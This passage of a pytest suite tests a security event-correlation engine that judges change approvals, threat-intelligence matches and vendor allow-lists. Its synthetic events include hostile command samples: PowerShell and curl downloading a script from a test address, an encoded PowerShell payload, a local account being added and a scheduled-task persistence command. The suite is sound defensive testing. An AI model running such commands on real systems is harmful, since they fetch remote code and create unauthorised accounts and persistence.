    res, c = run(dl_scenario(script)[:3] + [task("tk", t(5), "\\InvRefresh")])
    tbi = bi_of(res, "tk", "service_task")
    assert tbi.process_key == bi_of(res, "p", "process_start").process_key       # PROV: PI-A is the single namer
    assert derived(c, tbi).covered and tbi.bi_id in c.explanation_scopes[0].explained_bi_ids


# =========================================================================== authentication (§5.2.2 last row; row 3c)
def _auth(uid, ts, user="svc_backup", src="10.20.0.15", host="srv07"):
    return ev(uid, ts, event_id=4625, hostname=host, username=user, source_ip=src, provider=SEC, channel="Security",
              category="auth_failure", metadata={"EventRecordID": abs(hash(uid)) % 10**6})


AUTH_CHG = dict(scope_hosts=["srv07"], scope_principals=["svc_backup"], approved_sources=["10.20.0.15"])


@pytest.mark.parametrize("over,records,result", [
    ({}, None, "FULL"),
    ({"approved_sources": DROP}, None, "PARTIAL"),                               # row 3c / CTX-PART
    ({"scope_principals": DROP}, None, "PARTIAL"),
    ({"scope_principals": ["other"]}, None, "CONTRADICTED"),
    ({"approved_sources": ["10.20.0.16"]}, None, "CONTRADICTED"),
    ({"scope_hosts": ["srv08"]}, None, "UNRELATED"),
    ({"status": "rejected"}, None, "NOT_APPROVED"),
    ({}, "one_outside_window", "UNRELATED"),                                     # CI-9
])
def test_authentication_dimensions(over, records, result):
    recs = [_auth(f"a{i}", t(i)) for i in range(3)]
    if records == "one_outside_window":
        recs.append(_auth("late", datetime(2026, 3, 16, 13, 0, tzinfo=UTC)))
    res, c = run([change(**{**AUTH_CHG, **over})] + recs)
    cv = next(x for x in c.coverage if x.bi_kind == "authentication")
    assert cv.result == result


# =========================================================================== §5.2.3 threat intelligence
def ti_scene(*tis, dst="198.51.100.23", net_ts=T0):
    return [proc("p", cmd="bvagent.exe --sync", image=r"C:\Program Files\BackupVendor\bvagent.exe",
                 parent=r"C:\Windows\System32\services.exe"), net("n", net_ts, "{a}", dst), *tis]


@pytest.mark.parametrize("over,tier,grade,step", [
    ({}, "high", None, None),                                                                    # row 8a / TI-R6
    ({"confidence": "medium"}, "medium", "corroboration_grade", None),                           # row 8e / TI-R4
    ({"source_reliability": "community_unverified"}, "medium", "unverified", None),             # row 8f / TI-U3
    ({"shared_infrastructure": None}, "medium", "unverified", None),                            # sharing unknown
    ({"shared_infrastructure": True}, "low", None, 3),
    ({"confidence": "low"}, "low", None, 3),
    ({"last_seen": "2026-02-14"}, "high", None, None),                                           # 30.38 days -> medium? see below
    ({"indicator_type": "domain", "indicator": "evil.example"}, "low", None, 1),
    ({"indicator_type": "ipv6", "indicator": "2001:db8::1"}, "low", None, 1),
    ({"match_type": "cidr", "indicator": "198.51.100.0/24"}, "low", None, 1),
    ({"indicator": "198.51.100.24"}, "low", None, 1),
    ({"matched_event": "c:p"}, "low", None, 1),
    ({"matched_on": "observed_file_hash"}, "low", None, 1),
    ({"finding_basis": "internal_alert"}, "low", None, 2),                                       # row 9j / IND-I2e (circular)
    ({"first_seen_kind": "feed_ingestion"}, "low", None, 2),
    ({"first_seen_ref": DROP}, "low", None, 1),                                                  # defective record
    ({"first_seen_ref": "   "}, "low", None, 2),
    ({"first_seen": "2026-03-16T09:14:00Z"}, "low", None, 2),                                    # not strictly before
    ({"first_seen": "2026-03-17"}, "low", None, 2),
    ({"confidence": DROP}, "low", None, 1),
])
def test_ti_four_steps(over, tier, grade, step):
    res, c = run(ti_scene(ti("ti", **{"indicator": "198.51.100.23", "matched_event": "c:n", **over})))
    a = c.ti[0]
    if over == {"last_seen": "2026-02-14"}:                       # age = 30.38 real days, no flooring -> not high
        assert (a.tier, a.grade, a.age_days > 30) == ("medium", "corroboration_grade", True)
        return
    assert (a.tier, a.grade, a.failed_step) == (tier, grade, step), a.reason
    assert a.s2 is (tier == "high")


@pytest.mark.parametrize("last_seen,tier", [("2026-02-14T09:14:00Z", "high"), ("2026-02-14T09:13:00Z", "medium"),
                                            ("2025-12-16T09:14:00Z", "medium"), ("2025-12-16T09:13:00Z", "low"),
                                            ("2026-03-20", "high")])
def test_ti_age_limits_are_real_days_and_future_last_seen_is_age_zero(last_seen, tier):
    res, c = run(ti_scene(ti("ti", "198.51.100.23", "c:n", last_seen=last_seen)))
    assert c.ti[0].tier == tier
    if last_seen == "2026-03-20":
        assert c.ti[0].age_days == 0.0


def test_ti_matched_on_a_reimported_copy_maps_to_the_kept_record():
    copy = net("n", T0, "{a}", "198.51.100.23").model_copy(update={"event_uid": "c:n_copy", "record_ref": "export2#9"})
    res, c = run(ti_scene(copy, ti("ti", "198.51.100.23", "c:n_copy")))
    assert c.ti[0].tier == "high" and c.ti[0].matched_record_uid == "c:n"


def test_ti_per_observable_highest_tier_capped_by_shared_infrastructure():
    """§5.2.3: several TI records for one observable; CI-10 for the capped grade."""
    res, c = run(ti_scene(ti("t1", "198.51.100.23", "c:n"), ti("t2", "198.51.100.23", "c:n", confidence="medium")))
    assert c.ti_by_observable["OBS:198.51.100.23"].tier == "high"
    res, c = run(ti_scene(ti("t1", "198.51.100.23", "c:n"), ti("t2", "198.51.100.23", "c:n", shared_infrastructure=True)))
    o = c.ti_by_observable["OBS:198.51.100.23"]
    assert (o.tier, o.grade, o.capped) == ("medium", "unverified", True)


def test_ti_sha256_needs_a_tied_content_hash_record():
    """Rows 9e/9k, IND-I2f: a payload hash matches only a tied admissible content-hash record (PROV §5.1(4))."""
    hx = sha("agent.exe bytes")
    sha_ti = dict(indicator_type="sha256", matched_on="observed_file_hash")
    res, c = run(dl_scenario() + [ti("ti", hx, "c:h", **sha_ti)])
    assert c.ti[0].tier == "high" and c.ti[0].observable == hx
    untied = [e for e in dl_scenario() if e.event_uid != "c:px"]                  # no independent transfer confirmation
    res, c = run(untied + [ti("ti", hx, "c:h", **sha_ti)])
    assert (c.ti[0].tier, c.ti[0].failed_step) == ("low", 1)
    res, c = run(dl_scenario() + [ti("ti", sha("other"), "c:h", **sha_ti)])
    assert c.ti[0].tier == "low"


def test_row_8g_change_approval_never_touches_ti():
    """IND-I4 (8g) CTX part: the download is FULL-covered and explained locally, yet both TI matches keep their tiers."""
    hx = sha("agent.exe bytes")
    res, c = run(dl_scenario() + [ti("t1", "198.51.100.60", "c:n", confidence="medium"),
                                  ti("t2", hx, "c:h", confidence="medium", indicator_type="sha256", matched_on="observed_file_hash")])
    assert start_cov(res, c).result == "FULL"
    assert sorted((a.tier, a.grade) for a in c.ti) == [("medium", "corroboration_grade")] * 2


def test_row_9m_ti_matched_on_the_processes_own_connection_survives_proxy_ambiguity():
    rival = net("r", t(3), "{r}", "198.51.100.23", pid=4242, image=r"C:\Windows\System32\curl.exe")
    evs = ti_scene(ti("ti", "198.51.100.23", "c:n", confidence="medium"), net_ts=t(2)) + [
        proc("rp", pid=4242, guid="{r}", image=r"C:\Windows\System32\curl.exe", cmd="curl.exe http://198.51.100.23/inv.ps1"),
        rival, proxy("px", t(3), "198.51.100.23", "http://198.51.100.23/inv.ps1")]
    res, c = run(evs)
    assert "c:px" in res.unattributed_proxy and c.ti[0].tier == "medium"


# =========================================================================== §5.2.3 vendor endpoint lists
def vl_scene(*extra, version="9.4.0.112", dst="203.0.113.40"):
    return [proc("p", image=r"C:\Program Files\BackupVendor\bvagent.exe", parent=r"C:\Windows\System32\services.exe",
                 cmd="bvagent.exe --sync", FileVersion=version),
            net("n", datetime(2026, 3, 20, 1, 0, tzinfo=UTC), "{a}", dst, image=r"C:\Program Files\BackupVendor\bvagent.exe"),
            *extra]


SIG = AdmissibleSignature(publisher="BackupVendor Ltd", status="valid", source_doc_ref="hypothetical admissible source (B-3)")


def test_row_8d_and_ctx_sig_mitigation_needs_an_admissible_signature():
    """Row 8d / TI-VL / CTX-SIG: without an admissible code-signature record (B-3) the list never applies."""
    res, c = run(vl_scene(vlist(), ti("ti", "203.0.113.40", "c:n", confidence="medium")))
    v, a = c.vendor_lists[0], c.ti[0]
    assert v.result == "NOT_COVERING" and v.dimensions["publisher"] == "not_observable" and not vendor_list_mitigates(a, v)
    res, c = run(vl_scene(vlist(), ti("ti", "203.0.113.40", "c:n", confidence="medium")), signature=SIG)
    v, a = c.vendor_lists[0], c.ti[0]
    assert v.result == "MITIGATES" and a.tier == "medium" and vendor_list_mitigates(a, v)


def test_row_8b_a_vendor_list_never_mitigates_s2_or_low():
    res, c = run(vl_scene(vlist(), ti("ti", "203.0.113.40", "c:n")), signature=SIG)
    assert c.vendor_lists[0].result == "MITIGATES" and c.ti[0].tier == "high"
    assert not vendor_list_mitigates(c.ti[0], c.vendor_lists[0])
    res, c = run(vl_scene(vlist(), ti("ti", "203.0.113.40", "c:n", confidence="low")), signature=SIG)
    assert not vendor_list_mitigates(c.ti[0], c.vendor_lists[0])


@pytest.mark.parametrize("over,version,dim,limitation", [
    ({"covers_versions": ["9.3"]}, "9.4.0.112", "version_current", "reference_data_not_current_for_observed_version"),  # 8c / D4
    ({"list_version": "2025-12-01"}, "9.4.0.112", "version_current", "reference_data_not_current_for_observed_version"),
    ({"list_version": "2026-03-21"}, "9.4.0.112", "version_current", "reference_data_not_current_for_observed_version"),
    ({"source": "forum_post"}, "9.4.0.112", "authentic", "reference_data_not_applicable"),
    ({"document_sha256": "abc"}, "9.4.0.112", "authentic", "reference_data_not_applicable"),
    ({"process": "bvupdate.exe"}, "9.4.0.112", "process", "reference_data_not_applicable"),
    ({}, None, "version_current", "reference_data_not_applicable"),
])
def test_vendor_list_not_covering(over, version, dim, limitation):
    evs = vl_scene(vlist(**over), version=version) if version else [
        proc("p", image=r"C:\Program Files\BackupVendor\bvagent.exe", cmd="bvagent.exe --sync"),
        net("n", datetime(2026, 3, 20, 1, 0, tzinfo=UTC), "{a}", "203.0.113.40", image=r"C:\Program Files\BackupVendor\bvagent.exe"),
        vlist(**over)]
    res, c = run(evs, signature=SIG)
    v = c.vendor_lists[0]
    assert v.result == "NOT_COVERING" and v.dimensions[dim] != "match" and v.visibility_limitation == limitation
    assert v.rf6_observable is None                                            # NOT_COVERING: no RF6


def test_vendor_list_applicable_but_destination_not_listed_is_rf6():
    """CI-11: destination outside an applicable allow-list -> CONTRADICTED with RF6 on OBS:<destination>."""
    res, c = run(vl_scene(vlist(), dst="203.0.113.99"), signature=SIG)
    assert (c.vendor_lists[0].result, c.vendor_lists[0].rf6_observable) == ("CONTRADICTED", "OBS:203.0.113.99")
    bad_sig = SIG.model_copy(update={"status": "invalid"})
    res, c = run(vl_scene(vlist()), signature=bad_sig)
    assert c.vendor_lists[0].result == "NOT_COVERING"


# =========================================================================== gaps and inventories (rows 10, 11a, 11b; TRI-VIS, V3b)
def test_row_10_gap_overlaps_and_a_defective_gap_still_counts():
    res, c = run([gap("g1"), gap("g2", host="ws99"), gap("g3", end=None)])
    at = datetime(2026, 3, 16, 10, 0, tzinfo=UTC)
    assert c.gap_overlaps("ws31", at) == ["c:g1", "c:g3"]
    assert next(g for g in c.gaps if g.record_uid == "c:g3").defective                # missing gap_end: still a gap
    assert c.gap_overlaps("ws31", datetime(2026, 3, 18, tzinfo=UTC)) == ["c:g3"]


def test_rows_11a_11b_inventory_is_the_positive_statement_v3b_needs():
    s, e = datetime(2026, 3, 16, 9, tzinfo=UTC), datetime(2026, 3, 16, 10, tzinfo=UTC)
    res, c = run([inventory("i1")])
    assert c.inventory_complete("ws31", s, e) == ["c:i1"]                                # 11a
    res, c = run([inventory("i1", present=("process_creation_command_line", "network"))])
    assert c.inventory_complete("ws31", s, e) == []                                      # 11b: file telemetry not declared
    res, c = run([inventory("i1", end=None)])
    assert c.inventory_complete("ws31", s, e) == [] and c.inventories[0].defective      # a defective inventory states nothing
    res, c = run([inventory("i1", end="2026-03-16T09:30:00Z")])
    assert c.inventory_complete("ws31", s, e) == []                                      # does not cover the whole window
    res, c = run([inventory("i1", host="ws32")])
    assert c.inventory_complete("ws31", s, e) == []


# =========================================================================== determinism
def test_outputs_are_invariant_under_input_permutation():
    evs = (_example_524() + [ti("ti", "198.51.100.60", "c:n", confidence="medium")] + dl_scenario()[3:]
           + [gap("g1", host="adm05"), inventory("i1", host="adm05"), status_rec()])
    ref = run(evs)[1].model_dump(mode="json")
    rnd = random.Random(7)
    for _ in range(20):
        sh = evs[:]
        rnd.shuffle(sh)
        assert run(sh)[1].model_dump(mode="json") == ref


def test_executed_content_needs_a_fully_decodable_payload():
    assert executed_content(enc(SCRIPT)) == SCRIPT
    assert executed_content(enc(SCRIPT)[:-2]) is None                 # not whole base64 quanta
    assert executed_content("powershell -EncodedCommand " + base64.b64encode(b"abc").decode() + "A") is None
    assert executed_content(r"powershell -File C:\x.ps1") is None
    with pytest.raises(Exception):
        assess_vendor_list(None, None, None)                          # typed inputs are required (no silent defaults)


def test_row_8h_ti_and_rf6_on_the_same_destination_observable():
    """Row 8h / IND-I3 (CTX part): an applicable, current allow-list that does not list the destination gives RF6 on OBS:<dest>
    (manual review row 8h), and the corroboration-grade TI match is on that same observable; AGG counts them once (I-3)."""
    res, c = run(vl_scene(vlist(), ti("ti", "203.0.113.99", "c:n", confidence="medium"), dst="203.0.113.99"), signature=SIG)
    v, a = c.vendor_lists[0], c.ti[0]
    assert v.result == "CONTRADICTED" and (a.tier, a.grade) == ("medium", "corroboration_grade")
    assert v.rf6_observable == a.observable == "OBS:203.0.113.99"


def test_row_9e_edr_tied_payload_hash_is_edr_dependent():
    """Row 9e / IND-I2f: high-tier TI on the EDR content hash of the transferred file, tied non-circularly (EDR-dependent, B-2)."""
    hx = sha("inv.ps1 bytes")
    script = r"(New-Object Net.WebClient).DownloadFile('http://198.51.100.23/inv.ps1','C:\Users\Public\inv.ps1')"
    edr = ev("e", t(6), hostname="adm05", provider="ExampleEDR", category="edr_file",
             metadata={"edr_product": "ExampleEDR", "field_doc_ref": "assumed: synthetic test record", "hash_algorithm": "SHA256",
                       "hash": hx, "target_path": r"C:\Users\Public\inv.ps1", "event_time": t(6).isoformat(),
                       "process_guid": "{a}", "source_record_id": "edr-e"})
    evs = [proc(cmd=enc(script)), net("n", t(2), "{a}", "198.51.100.23"),
           proxy("px", t(3), "198.51.100.23", "http://198.51.100.23/inv.ps1"), edr,
           ti("ti", hx, "c:e", indicator_type="sha256", matched_on="observed_file_hash")]
    res, c = run(evs)
    assert (c.ti[0].tier, c.ti[0].s2, c.ti[0].edr_dependent) == ("high", True, True)


def test_row_6b_partial_configmgr_change_no_action_or_principal():
    """Row 6b / CTX-PART: action and principal undeclared -> PARTIAL, no effect, and not a context defect."""
    res, c = run([change(approved_actions=DROP, scope_principals=DROP), proc()])
    cv = start_cov(res, c)
    assert cv.result == "PARTIAL" and cv.effect == "none" and c.defects == []
    assert (cv.dimensions["action"], cv.dimensions["principal"]) == ("undeclared", "undeclared")


# =========================================================================== adversarial review 2026-12-05 (fail-closed corrections)
NAME_ONLY = dict(approved_content_ref=DROP, content_sha256_derived=DROP)


@pytest.mark.parametrize("case,result,defect", [
    ("principal_mismatch_and_name_only", "CONTRADICTED", True),
    ("configmgr_mismatch_and_name_only", "CONTRADICTED", True),
    ("name_only", "DEFECTIVE", True),
    ("not_approved_and_name_only", "NOT_APPROVED", True),
    ("full", "FULL", False),
    ("record_defective", "DEFECTIVE", True),
])
def test_ci1_a_definite_mismatch_outranks_an_action_defect_and_the_defect_is_kept(case, result, defect):
    """CI-1 (review): RF7 is never suppressed by an action defect; the defect itself is never lost (`context_defect`)."""
    evs = {e.event_uid: e for e in BASE()}
    if case == "principal_mismatch_and_name_only":
        evs["c:chg"], evs["c:p"] = change(approved_actions=[action(**NAME_ONLY)]), proc(user="CORP\\mallory")
    elif case == "configmgr_mismatch_and_name_only":
        evs["c:chg"], evs["c:apr"] = change(approved_actions=[action(**NAME_ONLY)]), approval(state="Pending")
    elif case == "name_only":
        evs["c:chg"] = change(approved_actions=[action(**NAME_ONLY)])
    elif case == "not_approved_and_name_only":
        evs["c:chg"] = change(status="rejected", approved_actions=[action(**NAME_ONLY)])
    elif case == "record_defective":
        evs["c:chg"] = change(window_start=DROP)
    res, c = run(list(evs.values()))
    cv = start_cov(res, c)
    assert (cv.result, cv.context_defect) == (result, defect)
    assert (f"PI:{cv.process_key}" in c.rf7_roots()) is (result == "CONTRADICTED")


def _flow_scene(script=SCRIPT, dst="198.51.100.77", **action_over):
    a = action(content_sha256_derived=sha(script), configmgr_script_name=DROP, **action_over)
    return [change(approved_actions=[a]), content(text=script), proc(cmd=enc(script)), net("n", t(2), "{a}", dst)]


@pytest.mark.parametrize("action_over,script,covered,listing,rf6", [
    ({}, SCRIPT, False, "not_listed", "OBS:198.51.100.77"),                         # declared [] and not entailed -> RF6
    ({"approved_destinations": ["198.51.100.78"]}, SCRIPT, False, "not_listed", "OBS:198.51.100.77"),
    ({"approved_destinations": DROP}, SCRIPT, False, "undeclared", None),            # undeclared: not covered, no mismatch
    ({"approved_destinations": ["198.51.100.77"]}, SCRIPT, True, "listed", None),
    ({}, "Invoke-RestMethod http://198.51.100.77/a", True, "not_listed", None),      # entailed: covered although not listed
])
def test_ci7_destination_outside_a_declared_approved_destinations_gives_rf6(action_over, script, covered, listing, rf6):
    """§5.2.2 results table: CONTRADICTED '(RF6 if the mismatch is a destination)'. The PI stays FULL (RF6's root is the
    observable), the flow stays a case-3 candidate, and an undeclared list is never a wildcard nor a mismatch."""
    res, c = run(_flow_scene(script, **action_over))
    assert start_cov(res, c).result == "FULL" and not c.rf7_roots()
    d = derived(c, bi_of(res, "n", "network_flow"))
    assert (d.covered, d.listing, d.rf6_observable) == (covered, listing, rf6)
    assert c.rf6_observables() == ([rf6] if rf6 else [])
    flow = bi_of(res, "n", "network_flow").bi_id
    assert (flow in c.explanation_scopes[0].case3_candidate_bi_ids) is (not covered)


def test_ci7_no_rf6_from_a_partial_process_or_for_paths():
    res, c = run([change(scope_principals=DROP), content(), proc(), net("n", t(2), "{a}", "198.51.100.77")])
    assert start_cov(res, c).result == "PARTIAL" and c.rf6_observables() == []      # PARTIAL explains and contradicts nothing
    res, c = run(dl_scenario("Invoke-RestMethod -Uri $u -OutFile $p", approved_destinations=["198.51.100.60"]))
    w = derived(c, bi_of(res, "w", "file_write"))
    assert (w.covered, w.listing, w.rf6_observable) == (False, "not_listed", None)  # §5.2.4 example: unlisted write is case-3


@pytest.mark.parametrize("field", ["approved_destinations", "approved_paths", "approved_access_targets"])
def test_malformed_listing_field_makes_the_change_record_defective(field):
    res, c = run([change(approved_actions=[action(**{field: "198.51.100.77"})]), *BASE()[1:]])
    cv = start_cov(res, c)
    assert cv.result == "DEFECTIVE" and any(f"{field} is not a list of strings" in r for r in cv.reasons)


def test_contested_configmgr_approval_never_supports_corroboration():
    """§5.2.2 contested -> DEFECTIVE: a contested 'Approved' record cannot hide that no valid record approves the script."""
    contested = approval("apr2").model_copy(update={"event_uid": "c:apr3",
                                                    "metadata": {**approval("apr2").metadata, "approver": "CORP\\other"}})
    res, c = run([change(), content(), approval(state="Pending"), approval("apr2"), contested, proc()])
    assert {"c:apr2", "c:apr3"} <= set(c.contested)
    cv = start_cov(res, c)
    assert (cv.result, cv.corroboration["product_approval"]) == ("CONTRADICTED", "mismatch")
    res, c = run([change(), content(), approval("apr2"), contested, proc()])
    assert start_cov(res, c).corroboration["product_approval"] == "not_observable"


def test_command_exact_beside_a_content_reference_entails_nothing():
    """'Entailed by the approved exact action': only the text whose identity was matched (here the approved content)."""
    res, c = run(_flow_scene(command_exact="powershell.exe Invoke-RestMethod http://198.51.100.77/a"))
    assert start_cov(res, c).dimensions["action"] == "match"
    d = derived(c, bi_of(res, "n", "network_flow"))
    assert not d.covered and d.rf6_observable == "OBS:198.51.100.77"


def test_mechanism_and_installer_full_paths_compare_as_full_paths():
    res, c = run([change(mechanism_images=[CCM]), *BASE()[1:]])
    assert start_cov(res, c).result == "FULL"
    res, c = run([change(mechanism_images=[r"C:\Temp\CcmExec.exe"]), *BASE()[1:]])
    assert start_cov(res, c).result == "UNRELATED"                                  # same base name, different path
    inst = action(approved_content_ref=DROP, content_sha256_derived=DROP, configmgr_script_name=DROP,
                  installer_image=r"\\pkg01\dist\bvsetup.exe")
    res, c = run([change(approved_actions=[inst]), proc(image=r"C:\Temp\bvsetup.exe", cmd="bvsetup.exe /s")])
    assert start_cov(res, c).dimensions["action"] == "mismatch"


def test_reversed_gap_window_is_defective_and_still_counts_and_gaps_void_inventories():
    res, c = run([gap("g1", start="2026-03-17T00:00:00Z", end="2026-03-16T00:00:00Z")])
    g = c.gaps[0]
    assert g.defective and c.gap_overlaps("ws31", datetime(2026, 3, 20, tzinfo=UTC)) == ["c:g1"]
    s, e = datetime(2026, 3, 16, 9, tzinfo=UTC), datetime(2026, 3, 16, 10, tzinfo=UTC)
    res, c = run([inventory("i1"), gap("g2", start="2026-03-16T09:50:00Z", end="2026-03-16T11:00:00Z")])
    assert c.inventory_complete("ws31", s, e) == []                 # V3b positive statement contested by an overlapping gap
    res, c = run([inventory("i1"), gap("g2", host="ws99")])
    assert c.inventory_complete("ws31", s, e) == ["c:i1"]
    bad = gap("g3").model_copy(update={"metadata": {**gap("g3").metadata, "missing": "network"}})
    res, c = run([inventory("i1"), bad])                            # malformed gap: defective, still counts
    assert c.gaps[0].defective and c.inventory_complete("ws31", s, e) == []


@pytest.mark.parametrize("value", ["true", "false", 1, 0, "unknown"])
def test_ti_unparsable_shared_infrastructure_is_a_defective_record(value):
    res, c = run(ti_scene(ti("ti", "198.51.100.23", "c:n", confidence="medium", shared_infrastructure=value)))
    assert (c.ti[0].tier, c.ti[0].failed_step) == ("low", 1)


def test_ti_any_shared_record_makes_the_observable_unverified():
    """CI-10 (review): corroboration-grade needs sharing explicitly false - not so while another record marks it shared."""
    res, c = run(ti_scene(ti("t1", "198.51.100.23", "c:n", confidence="medium"),
                          ti("t2", "198.51.100.23", "c:n", shared_infrastructure=True)))
    o = c.ti_by_observable["OBS:198.51.100.23"]
    assert (o.tier, o.grade, o.capped) == ("medium", "unverified", False)


# --------------------------------------------------------------------------- open cases A-D
def test_open_case_a_child_of_the_approved_script_is_exposed_never_authorised():
    """A: the approved text itself runs schtasks. CTX exposes the relationship (descendant key, per-BI attribution, exact
    command, approved content via the coverage record) and never authorises the child: its start and BIs stay case-3 candidates."""
    script = "schtasks.exe /create /tn InvRefresh /tr C:\\Windows\\CCM\\inv.cmd /sc daily"
    evs = [change(approved_actions=[action(content_sha256_derived=sha(script))]), content(text=script), approval(), proc(cmd=enc(script)),
           proc("pb", ts=t(3), pid=8800, image=r"C:\Windows\System32\schtasks.exe", parent=PS, ppid=7120, guid="{b}",
                cmd=r"schtasks.exe /create /tn InvRefresh /tr C:\Windows\CCM\inv.cmd /sc daily"),
           task("tk", t(4), "\\InvRefresh")]
    res, c = run(evs)
    scope = c.explanation_scopes[0]
    child = bi_of(res, "pb", "process_start")
    assert start_cov(res, c).result == "FULL" and not c.full_covered(child.process_key)
    assert scope.descendant_process_keys == [child.process_key] and scope.exact_command == enc(script)
    assert scope.case3_attribution[child.bi_id] == f"descendant:{child.process_key}"
    assert child.bi_id not in scope.explained_bi_ids
    tbi = bi_of(res, "tk", "service_task")
    assert tbi.bi_id not in scope.explained_bi_ids                  # never explained by CTX (AGG decides consistency)
    assert all(v == "same_pi" or v.startswith("descendant:") for v in scope.case3_attribution.values())


def test_open_case_b_no_logon_session_linkage_never_creates_full_or_explains():
    """B: a same-user, same-host process that is not a descendant is neither explained nor a case-3 candidate, its own
    coverage is not FULL, and the scope states that logon-session attribution was not evaluated."""
    sib = proc("sib", ts=t(30), pid=6100, guid="{s}", image=r"C:\Windows\System32\cmd.exe",
               parent=r"C:\Windows\System32\services.exe", ppid=700, cmd="cmd.exe /c net user x /add")
    res, c = run(BASE() + [sib])
    scope = c.explanation_scopes[0]
    sb = bi_of(res, "sib", "process_start")
    assert sb.bi_id not in scope.explained_bi_ids + scope.case3_candidate_bi_ids
    assert start_cov(res, c, "sib").result != "FULL" and scope.logon_session_attribution == "not_evaluated"


@pytest.mark.parametrize("version", [None, "9.4.0.112", "9.3.1", "garbage", ""])
def test_open_case_c_file_version_never_changes_a_vendor_list_decision_without_a_signature(version):
    """C: while B-3 stands the list never mitigates and never gives RF6, whatever the unverified FileVersion says (B-1)."""
    extra = {} if version is None else {"FileVersion": version}
    evs = [proc("p", image=r"C:\Program Files\BackupVendor\bvagent.exe", parent=r"C:\Windows\System32\services.exe",
                cmd="bvagent.exe --sync", **extra),
           net("n", datetime(2026, 3, 20, 1, 0, tzinfo=UTC), "{a}", "203.0.113.99", image=r"C:\Program Files\BackupVendor\bvagent.exe"),
           vlist(), ti("ti", "203.0.113.99", "c:n", confidence="medium")]
    res, c = run(evs)
    v = c.vendor_lists[0]
    assert v.result == "NOT_COVERING" and v.rf6_observable is None and v.visibility_limitation
    assert not vendor_list_mitigates(c.ti[0], v) and c.rf6_observables() == []
    assert bool(v.unverified_inputs) is (version not in (None, ""))


def test_open_case_d_approved_sources_only_narrows_authentication():
    """D: approved_sources never touches process-start coverage; for authentication it is one more required dimension."""
    for srcs in (DROP, ["10.20.0.15"], ["0.0.0.0"]):
        res, c = run([change(approved_sources=srcs), *BASE()[1:]])
        assert start_cov(res, c).result == "FULL" and "source" not in start_cov(res, c).dimensions
    res, c = run([change(**{**AUTH_CHG, "approved_sources": "10.20.0.15"}), _auth("a0", t(0))])
    assert next(x for x in c.coverage if x.bi_kind == "authentication").result == "DEFECTIVE"     # malformed list
    for srcs in (["10.20.0.0/24"], ["10.20.0.*"], ["10.20.0.015"]):
        res, c = run([change(**{**AUTH_CHG, "approved_sources": srcs}), _auth("a0", t(0))])
        assert next(x for x in c.coverage if x.bi_kind == "authentication").result != "FULL"    # no CIDR, wildcard or lax parse
